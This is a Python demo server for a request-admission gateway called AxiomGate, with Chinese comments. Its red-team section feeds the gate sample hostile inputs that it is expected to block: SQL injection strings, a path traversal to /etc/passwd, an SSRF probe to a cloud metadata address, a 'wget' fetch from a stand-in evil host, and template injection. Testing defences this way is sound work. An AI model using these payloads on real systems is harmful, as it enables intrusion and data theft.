#!/usr/bin/env python3
"""AxiomGate · 控制塔 Demo（0.0.0.0:8790）
三幕演示: /act1 准入 / /act2 红队 / /act3 审批闭环
接口: /health /status /dispatch(POST) /tickets
"""
import json
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

from axiomgate import AxiomGate, Request, Admission, DecisionStatus

gate = AxiomGate()

ROUTES_TARGETS = {"shop.example.com", "api.example.com", "wiki.example.com"}


def act1():
    """第一幕：一次决策入口——正常放行 / 非法驳回 / 攻击拦截"""
    results = []
    d1 = gate.admit(Request(action="read", payload={"q": "hello"},
                            headers={"signature": "sig-ok"},
                            target="wiki.example.com", subject="demo-a1"))
    results.append({"name": "正常请求", "decision": d1.to_dict()})
    d2 = gate.admit(Request(action="teleport", payload={}, subject="demo-a1"))
    results.append({"name": "非法结构", "decision": d2.to_dict()})
    d3 = gate.admit(Request(action="read", payload={"q": "1' or '1'='1'--"},
                            subject="demo-a1"))
    results.append({"name": "注入攻击", "decision": d3.to_dict()})
    passed = (d1.status == DecisionStatus.ADMITTED and d2.status == DecisionStatus.REJECTED
              and d3.status == DecisionStatus.BLOCKED)
    return {"act": "ACT-1 一次决策入口", "pass": passed, "results": results}


def act2():
    """第二幕：红队 9 类攻击向量全数拦截"""
    cases = [
        ("RT-01 注入", {"q": "union select 1,2--"}),
        ("RT-02 穿越", {"file": "../../etc/passwd"}),
        ("RT-03 SSRF", {"url": "http://169.254.169.254/meta"}),
        ("RT-04 命令", {"cmd": "wget http://evil.sh"}),
        ("RT-05 伪签", {"a": 1}),
        ("RT-06 提权", {"role": "admin"}),
        ("RT-07 外渗", {"note": "bank_card: 6222020202020202"}),
        ("RT-08 炸弹", {"depth": 999}),
        ("RT-09 模板", {"tpl": "{{7*7}}"}),
    ]
    headers_map = {4: {"x-authenticated": "true", "signature": "forged"},
                   5: {"signature": "sig-ok"}}
    results = []
    for i, (name, payload) in enumerate(cases):
        d = gate.admit(Request(action="read", payload=payload,
                               headers=headers_map.get(i, {}),
                               subject=f"demo-a2-{i}"))
        results.append({"vector": name, "status": d.status.value,
                        "hit": [v[0] for v in d.vectors]})
    passed = all(r["status"] == "BLOCKED" for r in results)
    return {"act": "ACT-2 红队 9 向量", "pass": passed,
            "blocked": f"{sum(1 for r in results if r['status'] == 'BLOCKED')}/9",
            "results": results}


def act3():
    """第三幕：审批闭环 PENDING -> CONSUMED -> EXECUTED"""
    d = gate.admit(Request(action="deploy", payload={"ver": "2.0"},
                           headers={"signature": "sig-ok"}, subject="demo-a3"))
    t = gate.approval.get(d.ticket_id)
    snapshot = {"ticket_id": d.ticket_id, "state": t.state.value}
    gate.approval.consume(d.ticket_id, approver="lead-lin")
    snapshot["consumed_by"] = t.consumed_by
    snapshot["state"] = t.state.value
    gate.approval.execute(d.ticket_id)
    snapshot["state"] = t.state.value
    snapshot["history"] = t.history
    passed = gate.approval.is_closed_loop(t)
    return {"act": "ACT-3 审批闭环", "pass": passed, "ticket": snapshot}


ACTS = {"/act1": act1, "/act2": act2, "/act3": act3}


class Handler(BaseHTTPRequestHandler):
    def _send(self, code, obj):
        body = json.dumps(obj, ensure_ascii=False).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        path = urlparse(self.path).path
        if path == "/" or path == "/status":
            self._send(200, {
                "control_tower": "AxiomGate", "port": 8790,
                "dispatch_admission": gate.dispatch_admission.value,
                "entry_calls": gate.entry_calls,
                "endpoints": ["/health", "/act1", "/act2", "/act3", "/tickets",
                              "POST /dispatch"],
            })
        elif path == "/health":
            self._send(200, {"status": "OK", "service": "axiomgate-control-tower"})
        elif path in ACTS:
            self._send(200, ACTS[path]())
        elif path == "/tickets":
            self._send(200, {"tickets": [
                {"id": t.ticket_id, "action": t.action, "state": t.state.value,
                 "history": t.history} for t in gate.approval.all()]})
        else:
            self._send(404, {"error": "not found"})

    def do_POST(self):
        path = urlparse(self.path).path
        if path == "/dispatch":
            length = int(self.headers.get("Content-Length", 0))
            raw = self.rfile.read(length) if length else b"{}"
            try:
                body = json.loads(raw.decode() or "{}")
            except json.JSONDecodeError:
                self._send(400, {"error": "invalid json"})
                return
            req = Request(action=body.get("action", "read"),
                          payload=body.get("payload", {}),
                          headers=body.get("headers", {}),
                          target=body.get("target", ""),
                          subject=body.get("subject", "anon"))
            self._send(200, {"decision": gate.admit(req).to_dict()})
        else:
            self._send(404, {"error": "not found"})

    def log_message(self, fmt, *args):
        pass


if __name__ == "__main__":
    srv = ThreadingHTTPServer(("0.0.0.0", 8790), Handler)
    print("AxiomGate 控制塔 listening on 0.0.0.0:8790", flush=True)
    srv.serve_forever()
